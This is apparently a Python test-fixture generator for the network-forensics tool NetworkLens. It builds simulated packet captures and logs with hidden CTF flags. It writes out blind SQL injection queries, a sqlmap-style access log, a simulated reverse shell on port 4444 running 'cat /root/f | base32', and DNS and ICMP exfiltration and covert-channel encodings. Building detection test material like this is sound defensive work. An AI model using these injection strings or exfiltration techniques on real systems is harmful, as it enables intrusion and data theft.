"""NetworkLens için flag'li ağ kayıtları üretir (scapy gerekir): python3 tests/ornekler.py KLASOR"""
import base64
import gzip
import os
import random
import ssl
import struct
import subprocess
import sys
import tempfile

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from scapy.all import ARP, DNS, DNSQR, DNSRR, ICMP, IP, TCP, UDP, Dot11, Dot11Beacon, Dot11Elt, Ether, Raw, RadioTap, fragment, wrpcap, wrpcapng  # noqa: E402

import ornekler_stego as S  # noqa: E402

A, B = "10.0.2.4", "10.0.2.5"
random.seed(9)


class Kayit:
    def __init__(self):
        self.p, self.z, self.port = [], 1766900000.0, 40000

    def ekle(self, x, dt=0.01):
        self.z += dt
        x.time = self.z
        self.p.append(x)

    def tcp(self, hedef, adimlar, src=A, sport=None, dt=0.002, karistir=False):
        """adimlar: [('>', veri) veya ('<', veri)]"""
        self.port += 1
        sp, dst = sport or self.port, B
        e = lambda a: Ether(src="02:00:00:00:00:01", dst="02:00:00:00:00:02") if a == src else Ether(src="02:00:00:00:00:02", dst="02:00:00:00:00:01")
        s, r = random.randrange(1 << 31), random.randrange(1 << 31)
        self.ekle(e(src) / IP(src=src, dst=dst) / TCP(sport=sp, dport=hedef, flags="S", seq=s), dt)
        self.ekle(e(dst) / IP(src=dst, dst=src) / TCP(sport=hedef, dport=sp, flags="SA", seq=r, ack=s + 1), dt)
        s, r = s + 1, r + 1
        self.ekle(e(src) / IP(src=src, dst=dst) / TCP(sport=sp, dport=hedef, flags="A", seq=s, ack=r), dt)
        for yon, v in adimlar:
            v = v if isinstance(v, bytes) else v.encode()
            k = []
            for i in range(0, len(v), 1400):
                d = v[i:i + 1400]
                if yon == ">":
                    k.append(e(src) / IP(src=src, dst=dst) / TCP(sport=sp, dport=hedef, flags="PA", seq=s, ack=r) / Raw(d))
                    s += len(d)
                else:
                    k.append(e(dst) / IP(src=dst, dst=src) / TCP(sport=hedef, dport=sp, flags="PA", seq=r, ack=s) / Raw(d))
                    r += len(d)
            if karistir and len(k) > 2:
                k = k[1::2] + k[::2] + k[:1]
            for x in k:
                self.ekle(x, dt)

    def http(self, istek, bas, cevap, **k):
        c = istek.split("\r\n\r\n")[0] if isinstance(istek, str) else None
        if c is not None and "Host:" not in istek:
            istek = istek.replace(" HTTP/1.1\r\n", " HTTP/1.1\r\nHost: site.local\r\n", 1)
        cevap = cevap if isinstance(cevap, bytes) else cevap.encode()
        self.tcp(80, [(">", istek), ("<", b"HTTP/1.1 200 OK\r\n" + bas.encode() + (b"" if "chunked" in bas else b"Content-Length: %d\r\n" % len(cevap)) + b"\r\n" + cevap)], **k)

    def dns(self, ad, tur="A", cevap=None, dt=0.05):
        i = random.randrange(65536)
        q = DNSQR(qname=ad, qtype=tur)
        self.ekle(Ether() / IP(src=A, dst="8.8.8.8") / UDP(sport=5353 + i % 900, dport=53) / DNS(id=i, rd=1, qd=q), dt)
        an = DNSRR(rrname=ad, type=tur, rdata=cevap if cevap is not None else "1.2.3.4") if tur in ("A", "TXT", "AAAA") else None
        self.ekle(Ether() / IP(src="8.8.8.8", dst=A) / UDP(sport=53, dport=5353 + i % 900) / DNS(id=i, qr=1, rd=1, ra=1, qd=q, an=an), dt)

    def bitir(self, ng=False, **k):
        y = tempfile.mktemp(suffix=".pcapng" if ng else ".pcap")
        (wrpcapng if ng else wrpcap)(y, self.p, **k)
        with open(y, "rb") as f:
            return f.read()


def olagan(k):
    """Dikkat dağıtan olağan trafik."""
    for a in ("www.google.com", "ubuntu.com", "cdn.jsdelivr.net", "api.github.com"):
        k.dns(a)
    for i in range(6):
        k.http(f"GET /sayfa{i}.html HTTP/1.1\r\nUser-Agent: Mozilla/5.0 (X11; Linux x86_64)\r\nAccept: */*\r\n\r\n", "Content-Type: text/html\r\n", "<html><body>" + "merhaba dunya " * 60 + "</body></html>")
    k.ekle(Ether() / ARP(psrc=A, pdst=B))
    for i in range(4):
        k.ekle(Ether() / IP(src=A, dst=B) / ICMP(id=7, seq=i) / Raw(bytes(range(16, 64))), 1)


TUSLAR = {**{chr(97 + i): (4 + i, 0) for i in range(26)}, **{chr(65 + i): (4 + i, 2) for i in range(26)}, **{c: (30 + i, 0) for i, c in enumerate("1234567890")}, "{": (47, 2), "}": (48, 2), "_": (45, 2), "\b": (42, 0)}


def usbmon(raporlar, uc=0x81):
    """linktype 220"""
    b = struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 262144, 220)
    for i, r in enumerate(raporlar):
        h = struct.pack("<QBBBBHBBqiiII", i, ord("C"), 1, uc, 3, 1, 45, 0, 1766900000 + i // 50, i % 50 * 20000, 0, len(r), len(r)) + bytes(8) + struct.pack("<iiII", 8, 0, 0, 0)
        b += struct.pack("<IIII", 1766900000 + i // 50, i % 50 * 20000, len(h) + len(r), len(h) + len(r)) + h + r
    return b


def tls(istek, cevap):
    """Gerçek bir TLS konuşması; (adımlar, anahtar günlüğü)"""
    d = tempfile.mkdtemp()
    subprocess.run(["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-keyout", d + "/k", "-out", d + "/c", "-days", "9", "-subj", "/CN=gizli.local"], check=True, capture_output=True)
    s = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    s.load_cert_chain(d + "/c", d + "/k")
    c = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    c.check_hostname, c.verify_mode = False, ssl.CERT_NONE
    c.keylog_filename = d + "/log"
    ci, co, si, so = (ssl.MemoryBIO() for _ in range(4))
    ist, sun = c.wrap_bio(ci, co, server_hostname="gizli.local"), s.wrap_bio(si, so, server_side=True)
    adim = []

    def tasi():
        for yon, a, b in ((">", co, si), ("<", so, ci)):
            v = a.read()
            if v:
                adim.append((yon, v))
                b.write(v)
    for _ in range(6):
        for x in (ist, sun):
            try:
                x.do_handshake()
            except ssl.SSLWantReadError:
                pass
            tasi()
    ist.write(istek)
    tasi()
    sun.read()
    sun.write(cevap)
    tasi()
    with open(d + "/log", "rb") as f:
        return adim, f.read()


def ulaw(x):
    import numpy as np
    x = np.clip(x, -32635, 32635).astype(int)
    s = (x < 0) * 128
    m = np.abs(x) + 132
    e = np.floor(np.log2(m)).astype(int) - 7
    return (~(s | e << 4 | (m >> e + 3) & 15) & 255).astype(np.uint8).tobytes()


def uret():
    T = {}
    f = lambda ad: "STMCTF{" + ad + "}"
    b64 = lambda s: base64.b64encode(s if isinstance(s, bytes) else s.encode()).decode()

    def ekle(ad, k, son="pcap", **kw):
        T[ad] = (son, k.bitir(son == "pcapng", **kw) if isinstance(k, Kayit) else k)

    def yeni():
        k = Kayit()
        olagan(k)
        return k
    k = yeni()
    k.http("GET /gizli.txt HTTP/1.1\r\n\r\n", "", f("web_acik"))
    ekle("web_acik", k)
    k = yeni()
    k.http("GET / HTTP/1.1\r\nAccept-Encoding: gzip\r\n\r\n", "Content-Encoding: gzip\r\n", gzip.compress(("<html>" + "x" * 300 + f("web_gzip")).encode()))
    ekle("web_gzip", k)
    k = yeni()
    z = gzip.compress(b"<p>" + b64(f("web_parcali_gzip")).encode() + b"</p>")
    k.http("GET /a HTTP/1.1\r\n\r\n", "Content-Encoding: gzip\r\nTransfer-Encoding: chunked\r\n", b"".join(b"%x\r\n" % len(z[i:i + 20]) + z[i:i + 20] + b"\r\n" for i in range(0, len(z), 20)) + b"0\r\n\r\n")
    ekle("web_parcali_gzip", k)
    k = yeni()
    k.http("POST /giris HTTP/1.1\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 35\r\n\r\nkullanici=ali&parola=Fenerbahce1907", "", "ok")
    k.http("GET /yedek.zip HTTP/1.1\r\n\r\n", "Content-Type: application/zip\r\n", S.zp({"flag.txt": f("web_parolali_zip")}, "Fenerbahce1907"))
    ekle("web_parolali_zip", k)
    k = yeni()
    g = S.png(S.lsb(S.foto(400, 300), f("web_yukleme").encode() + b"\0"))
    s = b"--XyZ\r\nContent-Disposition: form-data; name=\"f\"; filename=\"tatil.png\"\r\nContent-Type: image/png\r\n\r\n" + g + b"\r\n--XyZ--\r\n"
    k.tcp(80, [(">", b"POST /yukle HTTP/1.1\r\nHost: x\r\nContent-Type: multipart/form-data; boundary=XyZ\r\nContent-Length: %d\r\n\r\n" % len(s) + s), ("<", b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok")], karistir=True)
    ekle("web_yukleme", k)
    k = yeni()
    for h in f("web_ajan_harf"):
        k.http(f"GET / HTTP/1.1\r\nUser-Agent: {h}\r\n\r\n", "", "ok")
    ekle("web_ajan_harf", k)
    k = yeni()
    m = b64(f("web_cerez_parca"))
    for i in range(0, len(m), 5):
        k.http(f"GET /p?i={i} HTTP/1.1\r\nCookie: s={m[i:i + 5]}\r\n\r\n", "", "ok")
    ekle("web_cerez_parca", k)
    k = yeni()
    k.http("GET /x HTTP/1.1\r\nAuthorization: Basic " + b64("admin:" + f("web_basic")) + "\r\n\r\n", "", "ok")
    ekle("web_basic", k)
    # kör SQL injection: ikili arama, cevap boyu farklı
    k, lg = yeni(), []
    for n, h in enumerate(f("kor_sqli"), 1):
        a, b = 32, 127
        while a < b:
            o = (a + b) // 2
            d = ord(h) > o
            q = f"/urun?id=1%27%20AND%20ORD%28MID%28%28SELECT%20flag%20FROM%20gizli%20LIMIT%200%2C1%29%2C{n}%2C1%29%29%3E{o}--%20-"
            k.http(f"GET {q} HTTP/1.1\r\n\r\n", "", "Urun bulundu, stokta var" if d else "Yok")
            lg.append((q, 512 if d else 230))
            a, b = (o + 1, b) if d else (a, o)
    ekle("kor_sqli", k)
    lg2 = []
    for n, h in enumerate(f("log_kor_sqli"), 1):
        for c in "abcdefghijklmnopqrstuvwxyzSTMCF_{}0123456789":
            lg2.append((f"/item.php?id=1+and+substr((select+pass+from+users),{n},1)='{c}'", 1400 if c == h else 900))
            if c == h:
                break
    sat = [f'10.0.2.{random.randint(20, 90)} - - [28/Dec/2026:08:00:{i % 60:02d} +0300] "GET /index.html HTTP/1.1" 200 {random.randint(3000, 9000)} "-" "Mozilla/5.0"' for i in range(80)]
    sat += [f'10.0.2.4 - - [28/Dec/2026:08:10:{i % 60:02d} +0300] "GET {q} HTTP/1.1" 200 {b} "-" "sqlmap/1.8"' for i, (q, b) in enumerate(lg2)]
    ekle("log_kor_sqli", "\n".join(sat).encode(), "log")
    ekle("log_base64", "\n".join(sat[:60] + [f'10.0.2.4 - - [28/Dec/2026:08:10:01 +0300] "GET /a.php?q={b64(f("log_base64")).replace("=", "%3D")} HTTP/1.1" 404 12 "-" "curl/8"'] + sat[60:80]).encode(), "log")
    # dosya aktarımı
    k = yeni()
    g = S.png(S.lsb(S.foto(400, 300, 5), f("ftp_resim").encode() + b"\0"))
    k.tcp(21, [("<", "220 FTP hazir\r\n"), (">", "USER ayse\r\n"), ("<", "331 parola\r\n"), (">", "PASS kedi123\r\n"), ("<", "230 tamam\r\n"), (">", "PASV\r\n"), ("<", "227 Entering Passive Mode (10,0,2,5,195,80)\r\n"), (">", "RETR resim.png\r\n"), ("<", "150 geliyor\r\n226 bitti\r\n")])
    k.tcp(195 * 256 + 80, [("<", g)], karistir=True)
    ekle("ftp_resim", k)
    k = yeni()
    g = S.png(S.qr(f("tcp_ters_resim")))[::-1]
    k.tcp(4444, [(">", g)])
    ekle("tcp_ters_resim", k)
    k = yeni()
    k.tcp(9001, [(">", S.xor(f("tcp_xor") * 3, b"\x37\x5a")), ("<", b"ok")])
    ekle("tcp_xor", k)
    k = yeni()
    g = S.zp({"a/f.txt": f("tcp_karisik_zip") + "\n" * 5000 + "".join(random.choice("abcdef") for _ in range(9000))})
    k.tcp(9002, [(">", b"DOSYA zip\n" + g)], karistir=True)
    ekle("tcp_karisik_zip", k)
    k = yeni()
    k.tcp(4444, [(">", "$ "), ("<", "whoami\n"), (">", "root\n$ "), ("<", "cat /root/f | base32\n"), (">", base64.b32encode(f("ters_kabuk").encode()) + b"\n$ ")])
    ekle("ters_kabuk", k)
    k = yeni()
    k.tcp(23, [("<", "login: "), (">", "veli\r\n"), ("<", "Password: "), (">", "STMCTX\x7fF{telnex\x08t_sil}\x7fme}\r\n"), ("<", "Hosgeldin\r\n")])
    ekle("telnet_silme", k)
    k = yeni()
    ek = b64(S.zp({"not.txt": f("eposta_eki")}))
    k.tcp(25, [("<", "220 smtp\r\n"), (">", "EHLO a\r\nMAIL FROM:<a@x.tr>\r\nRCPT TO:<b@x.tr>\r\nDATA\r\n"), ("<", "354 go\r\n"),
               (">", "From: a@x.tr\r\nTo: b@x.tr\r\nSubject: rapor\r\nMIME-Version: 1.0\r\nContent-Type: multipart/mixed; boundary=\"qq\"\r\n\r\n--qq\r\nContent-Type: text/plain\r\n\r\nekte\r\n--qq\r\nContent-Type: application/zip; name=r.zip\r\nContent-Disposition: attachment; filename=r.zip\r\nContent-Transfer-Encoding: base64\r\n\r\n"
                + "\r\n".join(ek[i:i + 76] for i in range(0, len(ek), 76)) + "\r\n--qq--\r\n.\r\nQUIT\r\n")])
    ekle("eposta_eki", k)
    # DNS
    k = yeni()
    m = base64.b32encode(f("dns_base32").encode()).decode().rstrip("=").lower()
    for i in range(0, len(m), 9):
        k.dns(m[i:i + 9] + ".veri.kotu.com")
    ekle("dns_base32", k)
    k = yeni()
    m = f("dns_numarali_hex").encode().hex()
    p = [(i // 8, m[i:i + 8]) for i in range(0, len(m), 8)]
    random.shuffle(p)
    for n, d in p:
        k.dns(f"{d}.{n:02d}.kotu.com")
    ekle("dns_numarali_hex", k)
    k = yeni()
    m = S.png(S.qr(f("dns_resim"), 2)).hex()
    for i in range(0, len(m), 60):
        k.dns(m[i:i + 60] + ".t.kotu.com")
    ekle("dns_resim", k)
    k = yeni()                                          # cevap yok: her sorgu birkaç saniye sonra aynı numarayla yeniden gönderilmiş
    m = f("dns_tekrar").encode().hex()
    q = []
    for i in range(0, len(m), 10):
        n = random.randrange(65536)
        q += [(i / 10, i, n), (i / 10 + 5.4, i, n)]
    for _, i, n in sorted(q):
        k.ekle(Ether() / IP(src=A, dst="8.8.8.8") / UDP(sport=40000 + i, dport=53) / DNS(id=n, rd=1, qd=DNSQR(qname=m[i:i + 10] + ".kotu.com")), 1)
    ekle("dns_tekrar", k)
    k = yeni()
    m = b64(f("dns_txt"))
    for i in range(0, len(m), 8):
        k.dns(f"q{i}.kotu.com", "TXT", m[i:i + 8])
    ekle("dns_txt", k)
    # gizli kanallar
    e = Ether(src="02:00:00:00:00:01", dst="02:00:00:00:00:02")
    k = yeni()
    for i, h in enumerate(f("icmp_harf")):
        k.ekle(e / IP(src=A, dst=B) / ICMP(id=9, seq=i) / Raw(h.encode() + b"abcdefghijklmnop"), 0.5)
        k.ekle(Ether() / IP(src=B, dst=A) / ICMP(type=0, id=9, seq=i) / Raw(h.encode() + b"abcdefghijklmnop"), 0.01)
    ekle("icmp_harf", k)
    k = yeni()
    g = S.zp({"f.txt": f("icmp_dosya")})
    for i in range(0, len(g), 16):
        k.ekle(e / IP(src=A, dst=B) / ICMP(id=9, seq=i) / Raw(g[i:i + 16]), 0.5)
    ekle("icmp_dosya", k)
    for ad, ur in {"ttl_harf": lambda i, h: IP(src=A, dst=B, ttl=ord(h)) / UDP(sport=999, dport=888) / Raw(b"x"), "ipid_harf": lambda i, h: IP(src=A, dst=B, id=ord(h)) / TCP(sport=2000, dport=80, flags="S"),
                   "ipid_ust": lambda i, h: IP(src=A, dst=B, id=ord(h) << 8) / TCP(sport=2000, dport=80, flags="S"), "tcpseq_harf": lambda i, h: IP(src=A, dst=B) / TCP(sport=2000 + i, dport=80, flags="S", seq=ord(h) * 16777216 + i),
                   "port_harf": lambda i, h: IP(src=A, dst=B) / UDP(sport=5000, dport=ord(h)), "syn_port": lambda i, h: IP(src=A, dst=B) / TCP(sport=3000 + i, dport=8000 + ord(h) if False else ord(h), flags="S"), "icmp_boy": lambda i, h: IP(src=A, dst=B) / ICMP(seq=i) / Raw(b"A" * ord(h)),
                   "tcp_pencere": lambda i, h: IP(src=A, dst=B) / TCP(sport=2000, dport=80, flags="S", window=ord(h)), "acil_isaret": lambda i, h: IP(src=A, dst=B) / TCP(sport=2000, dport=80, flags="U", urgptr=ord(h))}.items():
        k = yeni()
        for i, h in enumerate(f(ad)):
            k.ekle(e / ur(i, h), 0.2)
            if i % 5 == 0:
                k.ekle(Ether() / IP(src="10.0.2.9", dst=B, ttl=64) / UDP(sport=7, dport=7777) / Raw(b"gurultu"), 0.1)
        ekle(ad, k)
    k = yeni()
    bit = "".join(f"{ord(c):08b}" for c in f("bayrak_bit"))
    for c in bit:
        k.ekle(e / IP(src=A, dst=B, tos=0) / TCP(sport=2000, dport=80, flags="S" if c == "0" else "F"), 0.1)
    ekle("bayrak_bit", k)
    k = yeni()
    k.ekle(e / IP(src=A, dst=B) / UDP(sport=1000, dport=1001) / Raw(b"."))
    for c in "".join(f"{ord(c):08b}" for c in f("zaman_bit")):
        k.ekle(e / IP(src=A, dst=B) / UDP(sport=1000, dport=1001) / Raw(b"."), 0.9 if c == "1" else 0.2)
    ekle("zaman_bit", k)
    k = yeni()
    for h in f("zaman_saniye"):
        k.ekle(e / IP(src=A, dst=B) / ICMP() / Raw(b"tik"), ord(h) / 10)
    k.ekle(e / IP(src=A, dst=B) / ICMP() / Raw(b"tik"), 1)
    k.p.sort(key=lambda x: x.time)
    ekle("zaman_saniye", k)
    k = yeni()
    m = f("mac_harf").ljust(18, "\0").encode()
    for i in range(0, 18, 6):
        k.ekle(Ether(src=":".join(f"{c:02x}" for c in m[i:i + 6])) / ARP())
    ekle("mac_harf", k)
    # diğer
    k = yeni()
    k.p[5].comment = b64(f("paket_yorumu")).encode()
    ekle("paket_yorumu", k, "pcapng")
    k = yeni()
    g = S.png(S.qr(f("udp_resim")))
    for i in range(0, len(g), 512):
        k.ekle(e / IP(src=A, dst=B) / UDP(sport=7000, dport=7001) / Raw(g[i:i + 512]))
    ekle("udp_resim", k)
    k = yeni()
    g = S.png(S.lsb(S.foto(60, 40), f("udp_sirasiz").encode() + b"\0"))
    p = [(j, g[i:i + 300]) for j, i in enumerate(range(0, len(g), 300))]
    random.shuffle(p)
    for j, d in p:
        k.ekle(e / IP(src=A, dst=B) / UDP(sport=7000, dport=7001) / Raw(struct.pack(">H", j) + d))
    ekle("udp_sirasiz", k)
    k = yeni()
    for x in fragment(IP(src=A, dst=B, id=77) / UDP(sport=7000, dport=7001) / Raw(b"A" * 3000 + b64(f("ip_parcali")).encode() + b"\n"), 500):
        k.ekle(e / x)
    ekle("ip_parcali", k)
    k = yeni()
    k.ekle(e / IP(src=A, dst=B) / UDP(sport=1069, dport=69) / Raw(b"\0\1gizli.bin\0octet\0"))
    g = f("tftp_dosya").encode() * 40
    for j, i in enumerate(range(0, len(g) + 1, 512), 1):
        k.ekle(Ether() / IP(src=B, dst=A) / UDP(sport=40069, dport=1069) / Raw(struct.pack(">HH", 3, j) + g[i:i + 512]))
        k.ekle(e / IP(src=A, dst=B) / UDP(sport=1069, dport=40069) / Raw(struct.pack(">HH", 4, j)))
    ekle("tftp_dosya", k)
    k = yeni()
    import numpy as np
    x = S.mors_ses("STMCTF{SESLIMESAJ}", b=0.06)
    x = np.interp(np.arange(0, len(x), S.HZ / 8000), np.arange(len(x)), x)
    g = ulaw(x)
    for j, i in enumerate(range(0, len(g), 160)):
        k.ekle(e / IP(src=A, dst=B) / UDP(sport=16384, dport=16386) / Raw(struct.pack(">BBHII", 0x80, 0, j, i, 0xABCD) + g[i:i + 160]), 0.02)
    ekle("SESLIMESAJ", k)
    ad, lg = tls(b"GET /sifreli.txt HTTP/1.1\r\nHost: gizli.local\r\n\r\n", b"HTTP/1.1 200 OK\r\nContent-Length: 40\r\n\r\n" + (f("tls_anahtarli") + "\n" * 40).encode()[:40])
    k = yeni()
    k.tcp(443, ad)
    T["tls_anahtarli"] = ("", {"trafik.pcap": k.bitir(), "sslkeys.log": lg})
    # USB klavye ve fare
    r = []
    for h in "not: x\b" + f("usb_klavye"):
        if h not in TUSLAR:
            h = {":": "a", " ": "b"}.get(h, h)
        t, mod = TUSLAR[h]
        r += [bytes([mod, 0, t, 0, 0, 0, 0, 0]), bytes(8)]
    ekle("usb_klavye", usbmon(r))
    im = np.asarray(S.yazi(f("usb_fare"), 700, 90, 44)) > 120
    r, x0, y0 = [], 0, 0

    def git(x, y, bas):
        nonlocal x0, y0
        while (x, y) != (x0, y0):
            dx, dy = max(-100, min(100, x - x0)), max(-100, min(100, y - y0))
            r.append(struct.pack("Bbbb", bas, dx, dy, 0))
            x0, y0 = x0 + dx, y0 + dy
    for y in range(0, 90, 2):
        b = False
        for x in range(700):
            if im[y, x] != b:
                git(x, y, 1 if b else 0)
                b = not b
    ekle("usb_fare", usbmon(r))
    # Wi-Fi ağ adları
    k = Kayit()
    m = f("wifi_adlari")
    for n in range(2):
        for i in range(0, len(m), 6):
            k.ekle(RadioTap() / Dot11(type=0, subtype=8, addr1="ff:ff:ff:ff:ff:ff", addr2=f"02:00:00:00:00:{i:02x}", addr3=f"02:00:00:00:00:{i:02x}") / Dot11Beacon() / Dot11Elt(ID="SSID", info=m[i:i + 6].encode()))
    ekle("wifi_adlari", k)
    # flag üç protokole bölünmüş
    k = yeni()
    m = f("uc_protokol")
    k.http("GET /1 HTTP/1.1\r\n\r\n", "", "parca 1: " + b64(m[:7]))
    k.tcp(5555, [(">", "parca 2: " + b64(m[7:12]) + "\n")])
    k.ekle(e / IP(src=A, dst=B) / UDP(sport=1, dport=2222) / Raw(("parca 3: " + b64(m[12:])).encode()))
    ekle("uc_protokol", k)
    # özel anahtar bir konuşmada (ROT13 + Base64), şifreli mesaj başka konuşmada
    import codecs

    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import padding, rsa
    a = rsa.generate_private_key(65537, 2048)
    pem = a.private_bytes(serialization.Encoding.PEM, serialization.PrivateFormat.PKCS8, serialization.NoEncryption()).decode()
    k = yeni()
    g = b64(codecs.encode(pem, "rot13"))
    k.http(f"POST /yedek HTTP/1.1\r\nContent-Type: text/plain\r\nContent-Length: {len(g)}\r\n\r\n" + g, "", "tamam")
    k.tcp(4444, [(">", "mesaj: " + b64(a.public_key().encrypt(f("rsa_anahtari_yakalandi").encode(), padding.OAEP(padding.MGF1(hashes.SHA256()), hashes.SHA256(), None))) + "\n"), ("<", "alindi\n")])
    ekle("rsa_anahtari_yakalandi", k)
    k = yeni()
    k.http("GET /z HTTP/1.1\r\n\r\n", "", f("zip_icinde_pcap")[::-1])
    ekle("zip_icinde_pcap", S.zp({"k.pcap": k.bitir()}), "zip")
    v = yeni()
    v.http("GET /z HTTP/1.1\r\n\r\n", "", b64(f("bozuk_kayit")) + "\n" * 20)
    v = v.bitir()
    ekle("bozuk_kayit", v[:-7])
    ekle("temiz", yeni())
    k = Kayit()
    for _ in range(8):
        olagan(k)
    for i in range(40):
        k.ekle(e / IP(src=A, dst=B, id=random.randrange(65536), ttl=64) / TCP(sport=random.randrange(1024, 65000), dport=443, flags="S", seq=random.randrange(1 << 32), window=64240), random.random())
    ekle("temiz_buyuk", k)
    return T


def yaz(klasor):
    os.makedirs(klasor, exist_ok=True)
    c = {}
    for ad, (son, v) in uret().items():
        y = os.path.join(klasor, ad + ("." + son if son else ""))
        if isinstance(v, dict):
            os.makedirs(y, exist_ok=True)
            for a, w in v.items():
                with open(os.path.join(y, a), "wb") as f:
                    f.write(w)
        else:
            with open(y, "wb") as f:
                f.write(v)
        c[ad] = y
    return c


if __name__ == "__main__":
    print(len(yaz(sys.argv[1])), "örnek hazır")
